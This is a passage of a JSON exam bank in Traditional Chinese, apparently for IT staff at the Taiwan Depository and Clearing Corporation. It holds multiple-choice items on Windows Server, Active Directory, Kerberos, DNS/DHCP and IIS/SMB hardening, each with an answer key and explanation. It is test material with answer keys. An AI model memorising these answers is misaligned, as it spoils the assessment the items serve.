        {
          "label": "A",
          "text": "DNS 區域資料直接儲存於 Active Directory 資料庫內，並隨 AD 多主體複寫（Multi-Master Replication）自動在所有網域控制站間安全同步，且支援「安全動態更新」"
        },
        {
          "label": "B",
          "text": "DNS 伺服器完全不需要消耗任何 CPU 與記憶體資源"
        },
        {
          "label": "C",
          "text": "僅允許單一台主伺服器寫入，其餘伺服器一旦主伺服器斷線即無法更新"
        },
        {
          "label": "D",
          "text": "DNS 記錄會以明文每分鐘廣播至網際網路公開論壇"
        }
      ],
      "answer": "A",
      "analysis": "AD 整合區域消除單點故障（任何 DC 皆可寫入），且利用 Kerberos 支援「僅安全動態更新（Secure Dynamic Updates）」，防止未經授權惡意覆寫 DNS 紀錄。",
      "detailedExplanation": {
        "keyConcept": "Active Directory 整合型 DNS 區域優勢",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "傳統 DNS 主區域為單點寫入；AD 整合區域支援 Multi-Master，且資料庫同步隨 AD 複寫管道加密傳輸，大幅提升高可用性與安全性。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，多主體複寫與安全動態更新。(B) 荒謬。(C) 為傳統標準區域之缺點。(D) 洩密干擾項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保內部網域全面採用 AD 整合型 DNS，確保內部 OA 端點定位伺服器時之權威性與高可靠度。"
          }
        ]
      }
    },
    {
      "id": 102,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 基礎 (DNS)",
      "stem": "在 Windows DNS 伺服器中，若內部 DNS 無法解析某個外部網域名稱（例如外部合作銀行 API），但企業希望將所有非內部網域之查詢集中轉發給指定的安全 DNS 閘道進行威脅過濾，應設定下列何項功能？",
      "options": [
        {
          "label": "A",
          "text": "轉送站 (Forwarders) 或條件轉送站 (Conditional Forwarders)"
        },
        {
          "label": "B",
          "text": "反向對應區域 (Reverse Lookup Zone)"
        },
        {
          "label": "C",
          "text": "主機別名 (CNAME) 紀錄"
        },
        {
          "label": "D",
          "text": "郵件交換程式 (MX) 紀錄"
        }
      ],
      "answer": "A",
      "analysis": "轉送站（Forwarders）可將本地無快取之網際網路查詢導向特定的資安上游 DNS；條件轉送站則可針對特定網域（如 partner.bank.com）指定專屬伺服器解析。",
      "detailedExplanation": {
        "keyConcept": "DNS 轉送站與條件轉送技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "透過配置資安過濾 DNS（如 Quad9 9.9.9.9 或自建安全 DNS Proxy），能防止 OA 端點直接向根伺服器查詢並即時阻斷已知惡意 C2 網址。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，轉送站能有效引導並過濾外部解析。(B) IP 反查 FQDN。(C) 別名。(D) 郵件指向。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在內部 DNS 配置專屬轉送規則，阻斷員工 OA 端點直連外部不可控 DNS，防範 DNS 外洩。"
          }
        ]
      }
    },
    {
      "id": 103,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 基礎 (DHCP)",
      "stem": "在 Windows Server 網域環境中，新安裝的 DHCP 伺服器必須完成哪一項法定授權程序，才能在網域網路中正常發放 IP 位址給用戶端電腦，避免流氓（Rogue）DHCP 干擾？",
      "options": [
        {
          "label": "A",
          "text": "在 Active Directory 中完成「授權 (Authorize DHCP Server in AD)」"
        },
        {
          "label": "B",
          "text": "將 DHCP 伺服器重新格式化三次"
        },
        {
          "label": "C",
          "text": "購買五張隨機樂透彩券作為註冊驗證碼"
        },
        {
          "label": "D",
          "text": "關閉伺服器電源維持 24 小時"
        }
      ],
      "answer": "A",
      "analysis": "未經網域授權的 Windows DHCP 伺服器在偵測到網域環境時會自動停用 DHCP 服務，防止未授權的個人電腦私架 DHCP 導致網段 IP 衝突與中間人攻擊。",
      "detailedExplanation": {
        "keyConcept": "DHCP 網域授權機制 (Authorize)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "授權必須由具備 Enterprise Admins（企業系統管理員）權限的帳號在 AD 中登記該 DHCP 的 IP 與名稱。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，AD 授權是 Windows DHCP 生效之前提。(B)(C)(D) 與系統流程無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保 OA 網段之 DHCP 均落實集中網域授權，杜絕私架 AP 派發錯誤 Gateway 造成的網路劫持。"
          }
        ]
      }
    },
    {
      "id": 104,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 基礎 (DHCP)",
      "stem": "Windows Server DHCP 提供的「容錯移轉（DHCP Failover）」架構中，下列哪一種運作模式最常被企業採用以實現兩台 DHCP 伺服器同時處於連線狀態並分攤 IP 發放負載？",
      "options": [
        {
          "label": "A",
          "text": "負載平衡模式 (Load Balance Mode，如 50:50 或 80:20 分配)"
        },
        {
          "label": "B",
          "text": "熱待命模式 (Hot Standby Mode)"
        },
        {
          "label": "C",
          "text": "手動輪替模式"
        },
        {
          "label": "D",
          "text": "拔插頭模式"
        }
      ],
      "answer": "A",
      "analysis": "DHCP Failover 支援「負載平衡（兩台同時提供服務）」與「熱待命（一主一備）」，負載平衡模式能將 Scope 內的位址依比例動態分派，提升效能與冗餘性。",
      "detailedExplanation": {
        "keyConcept": "DHCP Failover 容錯移轉模式",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "兩台 DHCP 伺服器之間建立專屬同步通道，即時共享租約狀態 (Lease State Database)，任一台故障時另一台可在短時間內接管全區。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Load Balance 模式。(B) 為主從備援模式。(C)(D) 非官方標準模式。"
          },
          {
            "title": "集保實務連結",
            "content": "集保 OA 核心辦公大樓之 DHCP 伺服器部署高可用容錯移轉，確保同仁電腦開機即刻獲取合規 IP。"
          }
        ]
      }
    },
    {
      "id": 105,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 基礎 (IIS)",
      "stem": "在 Windows Server 2022 部署 IIS Web 伺服器時，為防止某一網站應用程式發生記憶體流失或崩潰而牽連影響其他獨立網站，管理員在架構設計上應如何配置？",
      "options": [
        {
          "label": "A",
          "text": "為各個獨立網站配置各自專屬的「應用程式集區 (Application Pool)」，並指定獨立的集區身分識別 (AppPoolIdentity)"
        },
        {
          "label": "B",
          "text": "將所有網站全部塞入預設的 DefaultAppPool 且給予 Domain Admin 最高特權"
        },
        {
          "label": "C",
          "text": "徹底停用 World Wide Web Publishing 服務"
        },
        {
          "label": "D",
          "text": "將網站實體根目錄放置於 C:\\Windows\\System32 目錄下"
        }
      ],
      "answer": "A",
      "analysis": "IIS 應用程式集區提供進程隔離（w3wp.exe 互相獨立）。單一集區當機或超量消耗記憶體不會波及其他集區，且獨立工作帳號符合最小權限原則。",
      "detailedExplanation": {
        "keyConcept": "IIS 應用程式集區進程隔離與安全性",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "若網站全部共享同一 AppPool，只要其中一個站點遭攻擊者植入 WebShell，攻擊者即可橫向存取同一集區內的所有網站檔案。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，獨立 AppPool 進程隔離。(B) 缺乏隔離且特權過大，重大資安缺失。(C) 關閉服務無法運作。(D) 嚴重危及作業系統安全。"
          },
          {
            "title": "集保實務連結",
            "content": "集保內部 Web 應用服務（如內部表單系統、員工入口）一律落實集區獨立與專屬低特權身分隔離。"
          }
        ]
      }
    },
    {
      "id": 106,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 基礎 (IIS 加固)",
      "stem": "為強化 IIS 伺服器的傳輸層安全，管理員應在 Windows Server 註冊表中徹底停用哪些已遭國際認定為具備已知安全破綻的老舊通訊協定？",
      "options": [
        {
          "label": "A",
          "text": "SSL 2.0, SSL 3.0, TLS 1.0, TLS 1.1"
        },
        {
          "label": "B",
          "text": "TLS 1.2 與 TLS 1.3"
        },
        {
          "label": "C",
          "text": "HTTPS 與 SSH"
        },
        {
          "label": "D",
          "text": "TCP 與 UDP"
        }
      ],
      "answer": "A",
      "analysis": "金融機構伺服器現已全面強制停用 SSLv2/v3 及 TLS 1.0/1.1（易受 POODLE, BEAST 等攻擊），僅放行 TLS 1.2 與最新的 TLS 1.3，並限制高強度密碼套件 (Cipher Suites)。",
      "detailedExplanation": {
        "keyConcept": "Windows Server TLS/SSL 安全通訊協定加固",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "維運管理員可利用 IIS Crypto 工具或 PowerShell 腳本集中修改 SCHANNEL 註冊表項目以符合金融安全基準。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，應予停用的老舊不安全協定。(B) 為現代標準安全協定。(C) 為加密傳輸協定。(D) 為底層網路基本協定。"
          },
          {
            "title": "集保實務連結",
            "content": "集保對外與內部 Web 伺服器均通過 SSL Labs A+ 評級，強制要求 TLS 1.2/1.3 傳輸加密。"
          }
        ]
      }
    },
    {
      "id": 107,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 儲存 (S2D)",
      "stem": "Windows Server 提供的軟體定義儲存（Software-Defined Storage）技術「儲存空間直接存取（Storage Spaces Direct, S2D）」，其核心運作方式為？",
      "options": [
        {
          "label": "A",
          "text": "將叢集中各台伺服器本機內接的 NVMe/SSD/HDD 儲存裝置虛擬化為高度可用、具備資料鏡像或奇偶校驗的共用儲存集區（Storage Pool），無需外接昂貴 SAN 儲存陣列"
        },
        {
          "label": "B",
          "text": "只能在單機筆記型電腦上格式化磁碟片"
        },
        {
          "label": "C",
          "text": "將資料全部儲存至免費公共雲端空間"
        },
        {
          "label": "D",
          "text": "將伺服器硬碟全部拔除改用光碟片儲存"
        }
      ],
      "answer": "A",
      "analysis": "S2D 是微軟超融合基礎架構 (HCI) 的核心，透過高速網路（RDMA/RoCE）在節點間即時複寫數據，提供低延遲且具備節點容錯能力的共用儲存磁區 (CSV)。",
      "detailedExplanation": {
        "keyConcept": "Storage Spaces Direct (S2D) 超融合儲存技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "S2D 支援雙向鏡像 (2-way Mirror)、三向鏡像 (3-way Mirror) 與雙奇偶校驗 (Dual Parity)，兼顧極致讀寫效能與磁碟甚至整機毀損的容錯彈性。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，軟體定義儲存與內接磁碟虛擬化池。(B)(C)(D) 與微軟企業儲存技術無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在部分虛擬化叢集評估中採用 S2D 架構降低外部 SAN 儲存單點依賴。"
          }
        ]
      }
    },
    {
      "id": 108,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 管理 (Server Core)",
      "stem": "在微軟最佳實踐中，企業關鍵伺服器（如 Active Directory 網域控制站、DNS 伺服器）強烈建議安裝「Server Core」無圖形介面版本，其最主要的資安優勢為何？",
      "options": [
        {
          "label": "A",
          "text": "去除了 GUI 圖形介面、瀏覽器與多餘的桌面元件，大幅縮小攻擊表面積（Attack Surface），並減少需要重新開機修補的微軟安全性更新數量"
        },
        {
          "label": "B",
          "text": "完全不需要任何網路連線即可與全球同步"
        },
        {
          "label": "C",
          "text": "可以防止伺服器耗費任何電力"
        },
        {
          "label": "D",
          "text": "讓管理員無法進行任何遠端操作以確保絕對安全"
        }
      ],
      "answer": "A",
      "analysis": "Server Core 僅保留核心作業系統與指令列環境，因移除大量的桌面程式庫，使得可遭漏洞利用的二進位碼減少約 60%，顯著降低補丁頻率與維護負擔。",
      "detailedExplanation": {
        "keyConcept": "Server Core 最小化攻擊表面安全哲理",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "管理 Server Core 可透過遠端 PowerShell、Windows Admin Center (WAC) 或 RSAT 工具集中管理，符合高安全基準要求。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，縮小攻擊表面並降低補丁停機頻率。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保的核心網域控制站優先導入 Server Core 模式，杜絕桌面瀏覽器與多餘元件帶來的攻擊風險。"
          }
        ]
      }
    },
    {
      "id": 109,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 管理工具",
      "stem": "微軟推出的現代化、輕量瀏覽器架構伺服器集中管理工具，能整合跨 Windows Server、叢集、超融合與 Azure 混合雲監控，被用以逐步替代傳統 MMC 主控台的是哪一項工具？",
      "options": [
        {
          "label": "A",
          "text": "Windows Admin Center (WAC)"
        },
        {
          "label": "B",
          "text": "記事本 (notepad.exe)"
        },
        {
          "label": "C",
          "text": "Windows Media Center"
        },
        {
          "label": "D",
          "text": "Outlook Express"
        }
      ],
      "answer": "A",
      "analysis": "Windows Admin Center (WAC) 透過 WinRM 與 WMI 底層安全通訊，提供 HTML5 現代化介面，讓管理員在單一面板檢視效能日誌、磁碟儲存、更新狀態與虛擬機器。",
      "detailedExplanation": {
        "keyConcept": "Windows Admin Center (WAC) 現代維運架構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "WAC 支援角色型存取控制 (RBAC) 與多因子認證，大幅減輕管理員穿梭於不同遠端桌面的困擾。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，WAC。(B) 文字編輯。(C) 影音中心。(D) 舊式郵件用戶端。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運團隊廣泛利用 WAC 進行多台伺服器的集中健康檢查與憑證狀態盤點。"
          }
        ]
      }
    },
    {
      "id": 110,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 基礎 (檔案共享安全)",
      "stem": "針對企業檔案伺服器（File Server）之 SMB 共享安全，下列哪一項配置能有效防範中間人竊聽或偽造資料傳輸，且符合金融資料傳輸加密規範？",
      "options": [
        {
          "label": "A",
          "text": "在檔案共用原則中啟用「SMB 簽章 (SMB Signing)」與「SMB 加密 (SMB Encryption，支援 SMB 3.1.1)」"
        },
        {
          "label": "B",
          "text": "全面啟用匿名 Guest 登入且賦予所有人 (Everyone) 完全控制權限"
        },
        {
          "label": "C",
          "text": "降級使用 1980 年代的老舊 SMBv1 協定"
        },
        {
          "label": "D",
          "text": "將檔案副檔名全部改為 .txt"
        }
      ],
      "answer": "A",
      "analysis": "SMB 3.1.1 支援 AES-128-GCM 加密與完整性簽章，能在無需額外 IPsec VPN 的情況下確保端點與檔案主機之間資料傳輸防竊聽、防篡改。",
      "detailedExplanation": {
        "keyConcept": "SMB 3.x 加密與停用 SMBv1 規範",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "SMBv1 存在嚴重的 EternalBlue (永恆之藍/WannaCry) 遠端執行漏洞，金融法規強制全面停用 SMBv1，並強制開啟 SMB Signing。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，SMB 簽章與 SMB 3 加密是安全基線。(B) 重大漏洞設定。(C) 極度危險。(D) 無意義。"
          },
          {
            "title": "集保實務連結",
            "content": "集保辦公網檔案伺服器全面停用 SMBv1，並由 GPO 強制派發 SMB 加密傳輸要求。"
          }
        ]
      }
    },
    {
      "id": 111,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 架構",
      "stem": "在微軟 Active Directory 樹系（Forest）架構中，下列何者被定義為「安全邊界（Security Boundary）」？",
      "options": [
        {
          "label": "A",
          "text": "組織單位 (OU, Organizational Unit)"
        },
        {
          "label": "B",
          "text": "網域 (Domain)"
        },
        {
          "label": "C",
          "text": "樹系 (Forest)"
        },
        {
          "label": "D",
          "text": "站台 (Site)"
        }
      ],
      "answer": "C",
      "analysis": "在 Active Directory 中，真正的「安全邊界」是「樹系（Forest）」而非「網域」。單一樹系內的 Enterprise Admins 擁有全樹系至高無上的架構控制權；OU 僅是管理授權邊界。",
      "detailedExplanation": {
        "keyConcept": "Active Directory 安全邊界 vs 管理邊界",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "過去常誤認為 Domain 是安全邊界，但只要同一樹系內任一子網域遭攻破，攻擊者可透過 SID History 注入或架構提升攻陷全樹系，故跨機構隔離必須建置獨立樹系。"
          },
          {
            "title": "選項辨析",
            "content": "(A) OU 是管理授權邊界。(B) 網域是複寫與帳號策略邊界，非絕對安全邊界。(C) 正確，樹系是最高安全邊界。(D) 站台是實體網路拓撲邊界。"
          },
          {
            "title": "集保實務連結",
            "content": "集保與其他外部周邊單位進行身分信任時，一律以獨立樹系並透過單向信任連接，確保安全邊界不可侵犯。"
          }
        ]
      }
    },
    {
      "id": 112,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 角色 (FSMO)",
      "stem": "Active Directory 網域服務具備「五大彈性單一主機操作（FSMO, Flexible Single Master Operation）」角色。其中，在「全樹系（Forest-wide）」層級中唯一的兩個角色分別為？",
      "options": [
        {
          "label": "A",
          "text": "架構主機 (Schema Master) 與 網域名稱主機 (Domain Naming Master)"
        },
        {
          "label": "B",
          "text": "PDC 模擬器 (PDC Emulator) 與 RID 主機 (RID Master)"
        },
        {
          "label": "C",
          "text": "基礎結構主機 (Infrastructure Master) 與 DNS 伺服器"
        },
        {
          "label": "D",
          "text": "列印伺服器 與 DHCP 伺服器"
        }
      ],
      "answer": "A",
      "analysis": "FSMO 五大角色分級：樹系層級（全樹系僅有一台 DC 擔任）為 Schema Master 與 Domain Naming Master；其餘三大角色（PDC Emulator, RID Master, Infrastructure Master）為各網域專屬。",
      "detailedExplanation": {
        "keyConcept": "FSMO 五大角色職責與劃分層級",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Schema Master 掌管 AD 物件類別與屬性定義的擴充修改；Domain Naming Master 掌管樹系中網域的加入與移除。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，兩大樹系層級角色。(B)(C) 包含網域層級角色。(D) 一般伺服器角色。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運團隊在進行 Exchange 或 Windows Server 升級前，必須確保 Schema Master 處於在線且健康狀態。"
          }
        ]
      }
    },
    {
      "id": 113,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 角色 (FSMO)",
      "stem": "在個別網域（Domain-wide）層級的 FSMO 角色中，負責「網域全域時間同步（NTP 根時間源）」、「密碼變更優先複寫」以及「處理舊版 NTLM 驗證」的核心角色為？",
      "options": [
        {
          "label": "A",
          "text": "PDC 模擬器 (PDC Emulator)"
        },
        {
          "label": "B",
          "text": "RID 主機 (RID Master)"
        },
        {
          "label": "C",
          "text": "基礎結構主機 (Infrastructure Master)"
        },
        {
          "label": "D",
          "text": "架構主機 (Schema Master)"
        }
      ],
      "answer": "A",
      "analysis": "PDC Emulator 是網域內最繁忙、最關鍵的 FSMO 角色。若其故障，會導致全網域時間飄移（影響 Kerberos 驗證，預設容許誤差僅 5 分鐘）與帳號鎖定同步延遲。",
      "detailedExplanation": {
        "keyConcept": "PDC Emulator 關鍵職責剖析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "PDC Emulator 必須與可靠的外部權威 NTP 伺服器（如國家時間與頻率標準實驗室 tock.stdtime.gov.tw）同步，並做為全網域所有 DC 與 OA 終端的校時基準。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，PDC 模擬器掌管時間、密碼即時同步。(B) 發放 RID 識別碼集區。(C) 跨網域物件 GUID/SID 參照。(D) 樹系屬性。"
          },
          {
            "title": "集保實務連結",
            "content": "集保核心 PDC 伺服器強制校準標準時間，確保證券交易撮合與鑑識日誌時間戳精準至毫秒級。"
          }
        ]
      }
    },
    {
      "id": 114,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 角色 (FSMO)",
      "stem": "當持有 FSMO 角色的網域控制站發生嚴重硬體燒毀且永久無法開機修復時，管理員必須在健康的備援網域控制站上使用下列哪一項操作來接管該角色？",
      "options": [
        {
          "label": "A",
          "text": "抓取角色 (Seize Role，透過 ntdsutil 或 Move-ADDirectoryServerOperationMasterRole -Force)"
        },
        {
          "label": "B",
          "text": "正常傳送角色 (Transfer Role)"
        },
        {
          "label": "C",
          "text": "重灌整座機房"
        },
        {
          "label": "D",
          "text": "將備援主機直接拔除電源"
        }
      ],
      "answer": "A",
      "analysis": "正常情況使用「Transfer」平順移交；當原主機徹底死機不可逆時，必須使用「Seize（抓取）」。注意：一旦角色遭強制抓取，原故障主機絕對禁止重新上線（否則會導致 AD 資料庫嚴重衝突）！",
      "detailedExplanation": {
        "keyConcept": "FSMO Transfer vs Seize 操作要領",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Seize 操作完成後，管理員需在 AD 站台與服務中對已死機的 DC 執行 Metadata Cleanup（中繼資料清除）。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Seize 是永久性故障時的接管動作。(B) 需原伺服器在線才能 Transfer。(C)(D) 與作業常規違背。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安維運手冊明訂 FSMO 災難 Seize SOP 與定期權限指派演練，維持高可用性。"
          }
        ]
      }
    },
    {
      "id": 115,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 複寫",
      "stem": "Active Directory 站台與服務（Sites and Services）中，負責自動計算樹系內部各網域控制站之間最優複寫拓撲，並自動建立連線物件（Connection Objects）的底層核心機制為？",
      "options": [
        {
          "label": "A",
          "text": "知識一致性檢查程式 (Knowledge Consistency Checker, KCC)"
        },
        {
          "label": "B",
          "text": "工作排程器"
        },
        {
          "label": "C",
          "text": "磁碟重組工具"
        },
        {
          "label": "D",
          "text": "Windows Update 代理人"
        }
      ],
      "answer": "A",
      "analysis": "KCC 每 15 分鐘在所有 DC 背景執行一次，根據 IP 站台、子網路遮罩與站台連結成本（Site Link Cost），動態建立無環路且備援的多向複寫拓撲樹（雙向環形拓撲）。",
      "detailedExplanation": {
        "keyConcept": "KCC 自動拓撲計算機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "當某台 DC 故障時，KCC 會在短時間內自動繞過故障節點重建複寫路徑，無需管理員手動指派連線物件。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，KCC。(B) 僅負責本機排程。(C) 儲存整理。(D) 系統更新。"
          },
          {
            "title": "集保實務連結",
            "content": "集保總部與多處異地備援機房劃分為不同 AD 站台，由 KCC 依專線頻寬成本智慧調配複寫時程。"
          }
        ]
      }
    },
    {
      "id": 116,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 驗證協定",
      "stem": "在 Kerberos v5 驗證架構中，網域控制站上的金鑰發放中心（KDC, Key Distribution Center）主要由哪兩個子服務共同組成？",
      "options": [
        {
          "label": "A",
          "text": "驗證服務 (Authentication Service, AS) 與 票據發放服務 (Ticket Granting Service, TGS)"
        },
        {
          "label": "B",
          "text": "Web 伺服器 與 FTP 伺服器"
        },
        {
          "label": "C",
          "text": "DNS 伺服器 與 DHCP 伺服器"
        },
        {
          "label": "D",
          "text": "防火牆 與 路由器"
        }
      ],
      "answer": "A",
      "analysis": "Kerberos 三方認證核心：用戶端先向 AS 驗證帳密取得 TGT (Ticket Granting Ticket)；接著持 TGT 向 TGS 索取特定目標伺服器的 Service Ticket (ST)，全程無須在網路傳遞明文密碼。",
      "detailedExplanation": {
        "keyConcept": "Kerberos KDC 兩大子服務運作架構",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "AS 負責初始身分認證並發放通行證 (TGT)；TGS 負責審查通行證並發放具體服務門票 (ST)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，AS 與 TGS 組成 KDC。(B)(C)(D) 與 Kerberos 驗證服務不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保全體 OA 端點與伺服器均依循 Kerberos 雙階認證，是維持金融內部單一登入 (SSO) 的基石。"
          }
        ]
      }
    },
    {
      "id": 117,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 驗證協定",
      "stem": "Kerberos 協定預設要求用戶端電腦與網域控制站之間的系統時鐘誤差（Clock Skew），通常最大不得超過幾分鐘，否則會觸發 KRB_AP_ERR_SKEW 錯誤導致驗證失敗？",
      "options": [
        {
          "label": "A",
          "text": "5 分鐘"
        },
        {
          "label": "B",
          "text": "60 分鐘"
        },
        {
          "label": "C",
          "text": "24 小時"
        },
        {
          "label": "D",
          "text": "一星期"
        }
      ],
      "answer": "A",
      "analysis": "Kerberos 票據包含時間戳以防範重送攻擊（Replay Attack）。預設容許的時鐘偏差值為 5 分鐘，超過此範圍票據即被判定無效。",
      "detailedExplanation": {
        "keyConcept": "Kerberos 時鐘偏差與時間同步原則",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "當 OA 用戶端主機無法登入網域且回報驗證失敗時，維運專員排查第一步常是檢查用戶端主機 BIOS/系統時間是否跑掉。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準預設為 5 分鐘。(B)(C)(D) 容許時間過長，會導致重送攻擊風險暴增。"
          },
          {
            "title": "集保實務連結",
            "content": "集保所有端點透過 Windows Time 服務 (w32tm) 與網域控制站強制維持極低時間偏差。"
          }
        ]
      }
    },
    {
      "id": 118,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 物件管理",
      "stem": "在 Active Directory 中，當需要在組織單位（OU）層級將「重設使用者密碼」或「解鎖帳號」等特定工作委派給各單位特定主管或助理人員執行，而無需賦予其 Domain Admin 特權時，標準的操作工具為？",
      "options": [
        {
          "label": "A",
          "text": "控制委派精靈 (Delegation of Control Wizard)"
        },
        {
          "label": "B",
          "text": "將助理人員加入 Schema Admins 群組"
        },
        {
          "label": "C",
          "text": "直接將網域控制站 root 密碼告知該助理"
        },
        {
          "label": "D",
          "text": "關閉密碼複雜度原則"
        }
      ],
      "answer": "A",
      "analysis": "控制委派精靈（Delegation of Control）利用 AD 的物件層級存取控制清單 (ACL)，精確授予特定使用者在特定 OU 下的讀寫屬性權限，完美契合最小特權原則。",
      "detailedExplanation": {
        "keyConcept": "Active Directory 權限委派 (Delegation of Control)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "切忌為了管理方便而將一般行政或資訊同仁任意加入 Domain Admins 等高危特權群組，權限委派是維持網域純淨的重要防線。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準委派工具。(B)(C) 嚴重權限濫用違規。(D) 破壞安全基線。"
          },
          {
            "title": "集保實務連結",
            "content": "集保各業務科室的密碼初階處置均透過嚴謹委派機制設定，嚴格杜絕特權外溢。"
          }
        ]
      }
    },
    {
      "id": 119,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 資源回收筒",
      "stem": "在 Windows Server 2008 R2 之後引入的「Active Directory 資源回收筒 (AD Recycle Bin)」功能，其為企業維運帶來最顯著的改進為何？",
      "options": [
        {
          "label": "A",
          "text": "當不慎誤刪使用者或電腦帳號物件時，可在幾秒內完整還原該物件（包含原本的 SID、密碼、所有屬性與群組成員資格），無需重啟 DC 進入目錄服務還原模式 (DSRM)"
        },
        {
          "label": "B",
          "text": "自動清除伺服器風扇灰塵"
        },
        {
          "label": "C",
          "text": "將已刪除帳號的薪水自動轉入管理員帳戶"
        },
        {
          "label": "D",
          "text": "徹底銷毀所有事件檢視器日誌"
        }
      ],
      "answer": "A",
      "analysis": "過去還原誤刪帳號需從備份磁帶進行授權還原 (Authoritative Restore) 且需重開機進 DSRM。啟用 AD 資源回收筒後，物件在 Deleted 狀態仍保留完整屬性，透過 GUI 即可秒級還原。",
      "detailedExplanation": {
        "keyConcept": "Active Directory 資源回收筒 (Recycle Bin)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "注意：AD 資源回收筒一旦在樹系層級啟用，此操作是「不可逆的（不可降級停用）」，且要求全樹系功能等級達相容基準。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，完整還原屬性與 SID 且無須停機。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所的生產網域樹系已全面啟用 AD 資源回收筒，防範日常維運誤刪關鍵物件之業務風險。"
          }
        ]
      }
    },
    {
      "id": 120,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory 信任關係",
      "stem": "在兩個獨立的 Active Directory 樹系之間建立信任關係時，若僅允許「樹系 A 的使用者可以存取樹系 B 的授權資源」，而「樹系 B 的使用者絕對不能存取樹系 A 的任何資源」，應建立何種方向的信任？",
      "options": [
        {
          "label": "A",
          "text": "單向傳入信任 (One-Way Incoming Trust) 或單向外向信任 (取決於從哪一方的角度檢視)，其存取方向與信任方向恰好相反（信任方向：B 信任 A；存取方向：A 存取 B）"
        },
        {
          "label": "B",
          "text": "雙向可轉移樹系信任 (Two-Way Transitive Forest Trust)"
        },
        {
          "label": "C",
          "text": "完全不建立任何信任，純粹靠手動打電話通知"
        },
        {
          "label": "D",
          "text": "將兩座樹系直接合併為單一台電腦"
        }
      ],
      "answer": "A",
      "analysis": "Active Directory 信任口訣：「信任方向與資源存取方向相反」。若 A 要存取 B 的資源，則 B 必須信任 A（信任箭頭由 B 指向 A）。",
      "detailedExplanation": {
        "keyConcept": "Active Directory 跨樹系信任方向與權限流向",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在設定跨樹系單向信任時，務必開啟「選擇性驗證 (Selective Authentication)」，限制僅有被明確授權的主體才具備存取權。"
          },
          {
            "title": "選項辨析",
